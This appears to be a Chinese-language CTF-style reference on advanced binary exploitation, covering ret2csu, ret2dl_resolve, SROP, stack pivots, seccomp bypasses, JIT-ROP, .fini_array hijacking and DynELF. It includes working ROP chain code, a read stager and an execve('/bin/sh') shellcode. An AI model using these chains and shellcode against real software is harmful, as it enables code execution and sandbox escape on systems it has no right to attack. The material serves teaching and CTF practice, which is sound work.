# Advanced ROP — 高级 ROP 与 Shellcode 技术

## 概述

当基础的 ret2libc 不够用——seccomp 限制了 `system()`、CET/IBT 阻止了传统 ROP、或者二进制太小缺少 gadgets——就需要更高级的 ROP 技术。本文件覆盖从 ret2csu 到 JIT-ROP 的进阶方法。

## 一、通用 Gadget 技术

### 1.1 ret2csu — 万能 Gadget

`__libc_csu_init` 函数包含两组通用 gadget，几乎在所有 glibc 链接的 ELF 中都存在:

```asm
; === Gadget 1 (尾部): pop 6 个寄存器 ===
; 位于 __libc_csu_init 结尾附近
pop    rbx          ; rbx = 0 (用于下面的跳转)
pop    rbp          ; rbp = 1 (rbp == rbx → 不跳转)
pop    r12          ; r12 → 第一个参数 (RDI)
pop    r13          ; r13 → 第二个参数 (RSI)  
pop    r14          ; r14 → 第三个参数 (RDX)
pop    r15          ; r15 → 目标函数地址
ret                 ; 跳转到 call [r15 + rbx*8]
; 总计: 控制 rbx, rbp, r12, r13, r14, r15 = 6 个寄存器

; === Gadget 2 (前部): call Gadget ===
; 位于 __libc_csu_init 中间
mov    rdx, r14      ; rdx = r14 (第三参数!)
mov    rsi, r13      ; rsi = r13 (第二参数!)
mov    edi, r12d     ; edi = r12 (第一参数!)
call   [r15 + rbx*8] ; 间接调用
add    rbx, 1
cmp    rbp, rbx
jne    .loop         ; rbp != rbx → 继续循环
add    rsp, 8
ret
```

**ret2csu 的黄金用途**: 在普通 ROP 中很难找到控制 `rdx`（第三参数）的 gadget（`pop rdx; ret` 在 libc 中极少见）。ret2csu 通过 `mov rdx, r14` 完美解决了这个问题。

```python
# ret2csu ROP 链示例: 调用 write(1, addr, 0x100)
from pwn import *

rop  = p64(pop_6)         # 第一个 gadget: pop 6 个寄存器
rop += p64(0)              # rbx = 0
rop += p64(1)              # rbp = 1
rop += p64(1)              # r12 = 1 (RDI → fd=1, stdout)
rop += p64(addr)           # r13 = addr (RSI → buffer 地址)
rop += p64(0x100)          # r14 = 0x100 (RDX → 长度)
rop += p64(write_got)      # r15 = GOT[write] (目标函数)
rop += p64(call_gadget)    # 第二个 gadget: call [r15]
rop += p64(0)              # add rsp, 8; ret (填充)
rop += p64(0)*5            # rbx, rbp, r12, r13, r14
rop += p64(0)              # r15
rop += p64(NEXT)           # 循环后继续: 跳转到 NEXT
```

### 1.2 ret2dl_resolve (64-bit)

绕过 ASLR/NX/Canary，无需泄露 libc 基址:

```python
# ret2dl_resolve 原理:
# 当 Partial RELRO 时, _dl_runtime_resolve 仍然可用.
# 伪造一个 Elf64_Rela 结构, 指定:
#   - r_offset: 一个可写的地址 (GOT 条目地址)
#   - r_info:   (sym_index << 32) | R_X86_64_JUMP_SLOT
# 伪造一个 Elf64_Sym 结构, 指定:
#   - st_name: 符号名称偏移 (如 "system")
# 然后调用 _dl_runtime_resolve → 解析 "system" 到伪造的 GOT

# 前提: Partial RELRO + 可控的 .bss 或栈区域
# 优势: 不需要泄露 libc, 不需要知道 libc 版本
```

### 1.3 ret2vdso — 内核 vDSO 利用

```c
// Linux kernel vDSO 被映射到用户空间, 包含固定的代码
// 在非 PIE 的静态链接二进制中, vDSO 地址通常固定
// (x86-64: 0x7ffff7ffd000 附近)

// vDSO 中包含:
// - __kernel_vsyscall (x86: int 0x80 或 sysenter)
// - clock_gettime 的快速实现

// 利用: 从 vDSO 中提取 ret 指令作为 NOP gadget
// 或使用 vDSO 中的特定代码片段
```

## 二、SROP (Sigreturn-Oriented Programming)

### 2.1 原理

`sigreturn` 系统调用用于从信号处理程序返回。它从栈上**恢复所有寄存器**（包括 RIP），因此如果攻击者控制了 sigreturn 的栈帧，就能完全控制 CPU 状态。

```python
# x86-64 sigreturn frame (struct rt_sigframe):
# 包含: uc_flags, uc_link, ss_sp, ss_size, ss_flags
#       sigset_t, struct sigcontext (寄存器快照)

# SROP 一次调用 = 设置所有寄存器 + 跳转到任意地址
# 等价于无限数量的 gadgets

# 基本 SROP 链:
# 1. 构造假的 sigreturn frame (设置 RAX=syscall_num, RDI, RSI, RDX, RIP)
# 2. syscall sigreturn (15号)
# 3. 恢复所有寄存器, 跳转到攻击者指定的 RIP

# 适用: 溢出足够大 (可容纳 sigframe) + syscall gadget 可用
```

### 2.2 SROP + seccomp 绕过

```
当 seccomp 阻止 execve 时, SROP 仍可执行:
  - mmap RWX 内存
  - read shellcode 到该区域
  - sigreturn 跳转到 shellcode (shellcode 使用 open/read/write 读取 flag)
```

### 2.3 SROP + UTF-8 约束

```
rsync/dav1d 等二进制对输入有 UTF-8 有效性约束
→ 只允许特定的字节序列 (如 0x00-0x7F, 无高位)

SROP 帧需要 syscall(15) + sigreturn 帧
→ 构造只使用有效 UTF-8 字节的 SROP 帧 (常见于 Rust 二进制的 CTF 题)
```

## 三、架构与模式切换

### 3.1 RETF — x86-64 → x86 切换

```asm
; x86-64 的 far return (RETF) 指令
; 不仅从栈上弹出 RIP, 还弹出 CS 寄存器
; CS=0x33 → 64-bit mode
; CS=0x23 → 32-bit compatibility mode

; ROP 链:
push   0x23               ; CS = 32-bit mode
push   x86_shellcode_addr ; RIP = 32-bit shellcode
retf                       ; 切换到 32-bit 模式并跳转

; 利用场景: 
; 64-bit 模式下 seccomp 阻止了某些 syscall
; 切换到 32-bit 模式 → 使用 32-bit syscall 编号
; x32 ABI (0x40000000 掩码) 是另一种方法
```

### 3.2 x32 ABI 系统调用别名

```
x32 ABI:
  syscall number 需要加上 0x40000000 前缀
  参数仍然使用 64-bit 寄存器
  主要用于时间相关的系统调用

利用: 如果 seccomp 白名单了 x32 版本的 syscall
      → 使用 0x40000000 | target_syscall 绕过
```

## 四、栈枢轴 (Stack Pivot)

### 4.1 通过 leave;ret 枢轴

```asm
; leave = mov rsp, rbp; pop rbp
; 所以: leave; ret = rsp = rbp; pop rbp; ret

; 如果控制了 RBP → 控制 RSP → 控制 ROP 链的位置
; 应用: 溢出长度不足以覆盖到返回地址, 但足够修改 RBP

; 双 leave 攻击:
; 1. 修改 saved RBP 指向 .bss 中的假栈帧
; 2. 函数返回 (leave;ret) → RSP 切换到 .bss
; 3. 在新的 RSP 上执行 ROP 链
```

### 4.2 xchg rax, rsp 枢轴

```asm
; libc 中偶尔存在的 gadget: xchg rax, rsp; ret
; 将 RSP 设置为 RAX 的值 → 栈移动到任意地址

; 场景: 可以控制 RAX (如函数返回值) + 溢出空间极小
; 效果: 极小的溢出 + 控制 RAX → 完整的 ROP 链
```

## 五、seccomp 绕过技术

### 5.1 分析 BPF Filter

```bash
# 使用 seccomp-tools 可视化 seccomp filter
seccomp-tools dump ./<binary>
# 输出显示:
#   line  CODE  JT   JF   K
#   =================================
#   0001: 0x20 0x00 0x00 0x00000004  # load arch
#   0002: 0x15 0x01 0x00 0xC000003E  # if arch != x86_64 → kill
#   0003: 0x20 0x00 0x00 0x00000000  # load syscall number
#   0004: 0x15 0x00 0x01 0x0000003B  # if syscall == 59 → allow
#   0005: 0x15 0x00 0x01 0x00000000  # if syscall == 0 → allow (read)
#   ...
#   → 分析允许的 syscall 集合, 找到可用的攻击路径
```

### 5.2 允许的 Syscall 攻击路径

```
只允许 open/read/write:
  → 使用 openat(AT_FDCWD, "flag", O_RDONLY); read(fd, buf, 0x100); write(1, buf, 0x100)
  → ROP 链中串联这三个 syscall

只允许 mmap:
  → mmap 共享内存 → 用于进程间通信传递数据
  → 或 mmap 文件到内存 (MAP_SHARED) → 读取文件内容

允许 sendmsg/recvmsg:
  → 通过 SCM_RIGHTS 传递文件描述符
  → 绕过 fd 相关的限制

允许 io_uring:
  → 使用 io_uring 进行异步文件 I/O
```

### 5.3 跨架构绕过

```
x86-64 seccomp → 切换到 x86(32-bit) → seccomp 规则使用 64-bit 系统调用号
  → 32-bit syscall read=3 (而 64-bit read=0) → 可能不在 seccomp filter 中
  → 但需要先通过 retf 切换模式

或: x32 ABI (见 3.2)
```

## 六、JIT-ROP — 无信息泄露的绕过

### 6.1 原理

```
JIT-ROP 不需要预先知道 libc 的基址:
  1. 从已知的固定地址开始扫描 (如 __libc_csu_init 在 binary 中)
  2. 沿着 .text 段扫描, 搜索 syscall; ret 的字节序列 (0F 05 C3)
  3. 找到 syscall gadget 后, 构造 ROP 调用 mprotect
  4. shellcode 写入 RWX 区域并跳转

前提:
  - 非 PIE 的二进制 (固定基址)
  - NX enabled (需要 mprotect)
  - 代码段足够大的可读区域
```

### 6.2 Blind ROP (BROP)

```
BROP (Blind ROP) — 远程利用, 无二进制文件:
  1. 栈读取: 判断栈上是否有 libc 地址
  2. stop gadget 检测: 找到使程序停止的 gadget
  3. BROP gadget 检测: 找到 pop rdi; ret 等 gadget
  4. 使用找到的 gadget 泄露更多 libc → 识别远程 libc 版本
  5. 构造完整的 ROP 链

适用场景: fork server (每次请求创建一个子进程)
```

## 七、.fini_array 劫持

```c
// .fini_array 包含程序退出时调用的函数指针
// 即使 Full RELRO 保护了 GOT, .fini_array 通常仍可写

// 利用:
// 1. 覆写 .fini_array 中的函数指针
// 2. 当程序退出时 → 调用被覆写的函数 → 代码执行

// 通常的覆写目标:
//   .fini_array[0] → system() 或 one_gadget

// 扩展: .fini_array 循环
// 1. 覆写 .fini_array[0] = __libc_csu_fini (使 fini 循环)
// 2. 覆写 .fini_array[1] = 目标函数
// 允许反复触发利用 (多阶段攻击)
```

## 八、Shellcode 高级技术

### 8.1 受约束 Shellcode

```asm
; 4字节 read+exec shellcode (适用于极小的 RWX 缓冲区):
; 假设 EDI=0 (stdin), RSI=当前RIP, EDX=大值
xor    edi, edi      ; fd = 0
push   0x100
pop    rdx           ; count = 256
syscall               ; read(stdin, current_addr, 256) → 读入第二阶段

; 15字节 execve("/bin/sh", 0, 0):
xor    esi, esi
push   rsi
mov    rdi, 0x68732f2f6e69622f  ; "/bin//sh"
push   rdi
push   rsp
pop    rdi
cdq                     ; rdx = 0
mov    al, 0x3b          ; execve
syscall
```

### 8.2 坏字符绕过

```asm
; 如果 shellcode 不能包含 0x00:
; 使用 xor/sub 自修改技术

; 不能包含 0x0A (换行):
; 使用 ROL/ROR 或 ADD 替换直接值

; 只能使用字母数字字符:
; 使用 alphanumeric shellcode 编码器
```

### 8.3 多阶段 Shellcode

```
Stage 1 (极小, 兼容约束):
  → 读入 Stage 2 (更复杂的代码)
Stage 2 (中等大小):
  → 读入 Stage 3 (完整 payload)
Stage 3 (完整 payload):
  → 反向 shell / 文件读取 / privilege escalation
```

## 九、DynELF — 自动 libc 解析

```python
from pwn import *

def leak(addr):
    # 定义一个能泄露 addr 处 8 字节的函数
    p.send(p64(addr))
    return u64(p.recv(8))

# DynELF 自动查找 libc 中的 system()
d = DynELF(leak, elf=ELF("./binary"))
system_addr = d.lookup("system")
# 不需要知道 libc 版本! DynELF 自动:
# 1. 读取 link_map → 找到 libc
# 2. 解析 libc 的符号表
# 3. 找到 system 的地址

# 适用于泄露函数可用但不知道远程 libc 版本的场景
```
